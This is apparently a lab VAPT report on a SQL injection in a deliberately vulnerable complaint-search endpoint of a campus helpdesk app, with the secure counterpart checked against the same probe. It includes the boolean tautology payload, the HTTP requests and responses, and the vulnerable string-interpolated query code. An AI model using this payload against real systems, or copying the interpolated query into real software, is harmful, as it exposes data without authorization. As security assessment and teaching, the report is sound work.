# VAPT Assessment Report: CD-LAB-04 — SQL Injection (SQLi)

**Document Reference:** `CD-LAB-04-VAPT`  
**Assessment Date:** 2026-11-30  
**Assessor:** DevSecOps Coordinator / VAPT Analyst  
**Target Host:** `http://127.0.0.1:4001` (Lab) vs `http://127.0.0.1:4000` (Secure API)  
**Status:** **CONFIRMED VULNERABLE IN LAB; FULLY MITIGATED IN SECURE PRODUCTION**  

---

## 1. Executive Summary

During the Phase 4 assessment, the public complaint search endpoint `GET /lab/api/complaints/search?q=...` was evaluated for SQL injection. The vulnerability was confirmed: query parameter `q` is directly interpolated into the SQL statement via template literals (`WHERE subject = '${q}' OR subject LIKE '%${q}%' LIMIT 5`). Supplying a boolean injection payload (`NoSuchKeyword12345' OR '1'='1`) broke out of string quotation and forced the `WHERE` condition to evaluate to true for all rows, extracting complaints across all departments and creators without authorization.

In accordance with strict ethical rules of engagement, the proof-of-concept was strictly bounded:
1. `better-sqlite3` execution utilized single-statement `prepare().all()` (`db.exec()` forbidden), prohibiting stacked queries.
2. Projection was hardcoded to non-sensitive summary fields (`id`, `ticket_ref`, `subject`, `status`).
3. Results were restricted by a hard `LIMIT 5`.
4. Zero table drops, schema queries, or credential extractions were attempted.

In the secure CampusDesk implementation (`GET /api/complaints?q=...`), all search parameters are sanitized and passed via parameterized prepared statements (`LIKE ? ESCAPE '\'`), rendering SQL injection structurally impossible.

---

## 2. Technical Vulnerability Details

| Attribute | Specification |
| :--- | :--- |
| **Vulnerability Identifier** | `CD-LAB-04` |
| **CWE Classification** | [CWE-89: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')](https://cwe.mitre.org/data/definitions/89.html) |
| **OWASP Classification** | [OWASP Top 10:2021 A03 — Injection](https://owasp.org/Top10/A03_2021-Injection/) |
| **Vulnerable Route** | `GET /lab/api/complaints/search` in `lab/vulnerable/routes/complaints.ts` |
| **Secure Counterpart** | `GET /api/complaints?q=...` in `apps/api/src/routes/complaints.ts` |
| **Authentication Required** | **None** (Unauthenticated Public Endpoint) |
| **Payload Evaluated** | `NoSuchKeyword12345' OR '1'='1` |
| **Safety Boundary Verified** | Single statement, non-sensitive projection, hard `LIMIT 5` |

---

## 3. CVSS Severity Rating & Metric Rationales

### CVSS v3.1 Assessment (Verified)

- **Base Score:** **5.3** (Medium) — *Verified via FIRST.org CVSS v3.1 specification (`ISS = 0.2200`, `Impact = 1.4124`, `Exploitability = 3.8870`, `Roundup(1.4124 + 3.8870) = 5.3`)*
- **Vector String:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`

#### Metric Justifications
- **Attack Vector (AV: Network - N):** Accessible via standard HTTP GET query parameter.
- **Attack Complexity (AC: Low - L):** Trivial boolean injection payload with no timing or state dependencies.
- **Privileges Required (PR: None - N):** Accessible unauthenticated.
- **User Interaction (UI: None - N):** Requires no victim interaction.
- **Scope (S: Unchanged - U):** Confined to the complaints table within the SQLite database process.
- **Confidentiality Impact (C: Low - L):** Demonstrated extraction of complaint subjects across users, bounded by the 4-column projection and hard `LIMIT 5`. *(Note: Score reflects observed reality rather than theoretical worst-case full database compromise).*
- **Integrity Impact (I: None - N):** The executed query is a `SELECT` statement; single-statement prepared execution prevents stacked `UPDATE` or `DELETE` statements.
- **Availability Impact (A: None - N):** Does not crash or deny database availability.

*(Note: CVSS v4.0 provisional score removed during Phase 5 review; CVSS v3.1 is the authoritative verified rating.)*

---

## 4. Controlled Proof-of-Concept & Reproduction Steps

### Step 1: Benign Search Query (Baseline)
```http
GET /lab/api/complaints/search?q=Keyboard HTTP/1.1
Host: 127.0.0.1:4001
```

**Response:**
```json
{
  "success": true,
  "query": "Keyboard",
  "count": 1,
  "complaints": [
    {
      "id": "11111111-1111-4111-8111-000000000001",
      "ticket_ref": "CD-2026-0001",
      "subject": "Workstation keyboard malfunctioning in Lab 3",
      "status": "submitted"
    }
  ]
}
```

### Step 2: Non-Existent Query (Negative Control)
```http
GET /lab/api/complaints/search?q=NoSuchKeyword12345 HTTP/1.1
Host: 127.0.0.1:4001
```
**Response:** `{"success": true, "query": "NoSuchKeyword12345", "count": 0, "complaints": []}`.

### Step 3: Injected Boolean Condition (Tautology Probe)
```http
GET /lab/api/complaints/search?q=NoSuchKeyword12345'%20OR%20'1'='1 HTTP/1.1
Host: 127.0.0.1:4001
```

**Backend Query Formed by String Interpolation:**
```sql
SELECT id, ticket_ref, subject, status FROM complaints 
WHERE subject = 'NoSuchKeyword12345' OR '1'='1' OR subject LIKE '%NoSuchKeyword12345' OR '1'='1%' 
LIMIT 5
```

**Observed Vulnerable Response:**
```json
{
  "success": true,
  "vulnerability": "CD-LAB-04: SQL Injection - Raw string concatenation in query",
  "query": "NoSuchKeyword12345' OR '1'='1",
  "count": 4,
  "complaints": [
    {
      "id": "11111111-1111-4111-8111-000000000001",
      "ticket_ref": "CD-2026-0001",
      "subject": "Workstation keyboard malfunctioning in Lab 3",
      "status": "submitted"
    },
    {
      "id": "11111111-1111-4111-8111-000000000002",
      "ticket_ref": "CD-2026-0002",
      "subject": "ECE Oscilloscope Calibration Error",
      "status": "assigned"
    },
    {
      "id": "11111111-1111-4111-8111-000000000003",
      "ticket_ref": "CD-2026-0003",
      "subject": "CSE Unassigned Workstation",
      "status": "submitted"
    },
    {
      "id": "11111111-1111-4111-8111-000000000004",
      "ticket_ref": "CD-2026-0004",
      "subject": "Hostel Wi-Fi Signal Degradation in Block B",
      "status": "in_progress"
    }
  ]
}
```
**Observation:** The boolean condition `'1'='1'` evaluated to true for every record in the table, bypassing keyword matching entirely and returning 4 complaint records across distinct departments.

---

## 5. Secure Counterpart Verification

The identical probe was submitted to the secure API (`http://127.0.0.1:4000`):

```http
GET /api/complaints?q=NoSuchKeyword12345'%20OR%20'1'='1 HTTP/1.1
Host: 127.0.0.1:4000
Cookie: campusdesk_session=[REDACTED]
```

**Observed Secure Response:**
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{
  "success": true,
  "data": [],
  "pagination": {
    "page": 1,
    "limit": 20,
    "total": 0,
    "totalPages": 0
  }
}
```

**Root Cause Comparison:**
- **Vulnerable Code (`lab/vulnerable/routes/complaints.ts`):**
  ```typescript
  // Flaw: Direct string interpolation into SQL query string
  const sql = `SELECT id, ticket_ref, subject, status FROM complaints WHERE subject = '${q}' OR subject LIKE '%${q}%' LIMIT 5`;
  const rows = db.prepare(sql).all();
  ```
- **Secure Code (`apps/api/src/repositories/complaint.repository.ts`):**
  ```typescript
  // Secure: Parameterized query binding via better-sqlite3
  const pattern = `%${sanitizeLikePattern(query.q)}%`;
  conditions.push("(c.subject LIKE ? ESCAPE '\\' OR c.ticket_ref LIKE ? ESCAPE '\\')");
  params.push(pattern, pattern);
  ```

---

## 6. Evidence References
- **Raw HTTP Traffic:** [`lab/evidence/vapt/CD-LAB-04/raw-traffic.json`](../evidence/vapt/CD-LAB-04/raw-traffic.json)
- **Detailed Evidence Dossier:** [`lab/evidence/vapt/CD-LAB-04/evidence.md`](../evidence/vapt/CD-LAB-04/evidence.md)
- **Screenshot:** [`lab/evidence/vapt/screenshots/vapt-04-sqli-tautology-results.png`](../evidence/vapt/screenshots/vapt-04-sqli-tautology-results.png)
- **Automated Test ID:** `VAPT-04-LAB` & `VAPT-04-SEC` in `lab/reports/VAPT_EXECUTION_REGISTER.md`

---

## 7. Recommended Remediation (For Phase 5)
1. **Parameterized Statements Everywhere:** Enforce parameterized queries (`db.prepare('... WHERE subject LIKE ?').all(param)`) across all database queries.
2. **Wildcard & Escape Sanitization:** Escape SQL `LIKE` meta-characters (`%`, `_`, `\`) with a dedicated escape character.
3. **Automated Static Analysis:** Enforce Semgrep rules to detect string interpolation in SQL query builders.
